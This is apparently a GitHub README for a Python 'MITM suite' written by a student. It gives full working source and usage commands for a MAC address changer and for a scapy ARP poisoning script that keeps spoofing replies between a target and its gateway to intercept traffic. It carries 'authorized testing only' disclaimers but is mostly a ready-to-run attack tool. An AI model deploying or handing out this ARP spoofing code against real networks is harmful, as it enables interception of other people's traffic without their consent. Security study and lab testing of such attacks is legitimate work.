# python-mitm-suite
Python toolkit combining MAC address modification and ARP poisoning to demonstrate MITM attacks (for authorized testing only). (MAC adresi değiştirme ve ARP zehirleme kombinasyonu ile MITM saldırılarını gösteren Python araç seti — yalnızca yetkili testler için.)

#  Python-MAC-Değiştirici

Gizlilik ve güvenlik amacıyla ağ arayüzünüzün MAC adresini değiştirmek için basit bir Python aracı.  
*(English: A simple Python tool to change your network interface's MAC address for privacy and security.)*

---

##  Kullanım

1. Terminali aç ve bu dizine git:
   ```bash
   cd Python-MAC-Değiştirici
   ```

2. Komutu çalıştır:
   ```bash
   sudo python3 mac_changer.py -i eth0 -m 00:11:22:33:44:55
   ```

3. Örnek çıktı:
   ```
   MyMacChanger started!
   [+] Changing MAC address of eth0 to 00:11:22:33:44:55
   [+] Success! New MAC address: 00:11:22:33:44:55
   ```

---

##  Kod

```python
import subprocess
import optparse
import re

def get_user_input():
    parse_object = optparse.OptionParser()
    parse_object.add_option("-i", "--interface", dest="interface", help="Değiştirilecek arayüz!")
    parse_object.add_option("-m", "--mac", dest="mac_address", help="Yeni MAC adresi")
    (user_input, arguments) = parse_object.parse_args()

    if not user_input.interface:
        parse_object.error("Please specify an interface, use --help for more info.")
    elif not user_input.mac_address:
        parse_object.error("Please specify a MAC address, use --help for more info.")

    return user_input

def change_mac_address(user_interface, user_mac_address):
    print(f"[+] Changing MAC address of {user_interface} to {user_mac_address}")
    subprocess.call(["ifconfig", user_interface, "down"])
    subprocess.call(["ifconfig", user_interface, "hw", "ether", user_mac_address])
    subprocess.call(["ifconfig", user_interface, "up"])

def control_new_mac(interface):
    ifconfig = subprocess.check_output(["ifconfig", interface]).decode("utf-8")
    new_mac = re.search(r"\w\w:\w\w:\w\w:\w\w:\w\w:\w\w", ifconfig)
    if new_mac:
        return new_mac.group(0)
    else:
        return None

print("MyMacChanger started!")

user_input = get_user_input()
change_mac_address(user_input.interface, user_input.mac_address)

finalized_mac = control_new_mac(user_input.interface)

if finalized_mac == user_input.mac_address:
    print(f"[+] Success! New MAC address: {finalized_mac}")
else:
    print("[-] Error: MAC address did not change.")
```

---

##  Uyarılar
- Bu script sadece **Linux** sistemlerde test edilmiştir.  
- Komutları **root (sudo)** yetkisiyle çalıştırmanız gerekir.  
- Yalnızca **etik (ethical hacking)** ve **öğrenme amaçlı** kullanılmalıdır.  

---

##  Yazar
**Enes Nergiz**  
Bilgisayar Mühendisliği Öğrencisi | Siber Güvenlik ve Ağ Meraklısı  
 İletişim: [energiz2310@gmail.com]  
 GitHub: [https://github.com/enesnergiz](https://github.com/enesnergiz)

---

##  Etiketler
`python` `network` `mac-changer` `cybersecurity` `linux` `ethical-hacking`


---

## ARP Poisoning (ARP Zehirleme) Scripti

Aşağıdaki Python scripti, `scapy` kullanarak basit bir ARP zehirleme (ARP poisoning/ARP spoofing) saldırısı gerçekleştirir. Bu örnek **öğrenme ve test amaçlı** verilmiştir; yalnızca **izinli** ortamlarda kullanın.

**Kullanım:**
```bash
sudo python3 arp_poison.py -t 192.168.1.10 -g 192.168.1.1
```

**Script:**
```python
import scapy.all as scapy
import time
import optparse

def get_mac_address(ip):
    arp_request_packet = scapy.ARP(pdst=ip)
    #scapy.ls(scapy.ARP())
    broadcast_packet = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    #scapy.ls(scapy.Ether())
    combined_packet = broadcast_packet/arp_request_packet
    answered_list = scapy.srp(combined_packet,timeout=1,verbose=False)[0]

    return answered_list[0][1].hwsrc

def arp_poisoning(target_ip,poisoned_ip):

    target_mac = get_mac_address(target_ip)

    arp_response = scapy.ARP(op=2,pdst=target_ip,hwdst=target_mac,psrc=poisoned_ip)
    scapy.send(arp_response,verbose=False)
    #scapy.ls(scapy.ARP())

def reset_operation(fooled_ip,gateway_ip):

    fooled_mac = get_mac_address(fooled_ip)
    gateway_mac = get_mac_address(gateway_ip)

    arp_response = scapy.ARP(op=2,pdst=fooled_ip,hwdst=fooled_mac,psrc=gateway_ip,hwsrc=gateway_mac)
    scapy.send(arp_response,verbose=False,count=6)

def get_user_input():
    parse_object = optparse.OptionParser()

    parse_object.add_option("-t", "--target",dest="target_ip",help="Enter Target IP")
    parse_object.add_option("-g","--gateway",dest="gateway_ip",help="Enter Gateway IP")

    options = parse_object.parse_args()[0]

    if not options.target_ip:
        print("Enter Target IP")

    if not options.gateway_ip:
        print("Enter Gateway IP")

    return options

number = 0

user_ips = get_user_input()
user_target_ip = user_ips.target_ip
user_gateway_ip = user_ips.gateway_ip

try:
    while True:

        arp_poisoning(user_target_ip,user_gateway_ip)
        arp_poisoning(user_gateway_ip,user_target_ip)

        number += 2

        print("
Sending packets " + str(number),end="")

        time.sleep(3)
except KeyboardInterrupt:
    print("
Quit & Reset")
    reset_operation(user_target_ip,user_gateway_ip)
    reset_operation(user_gateway_ip,user_target_ip)
```

---



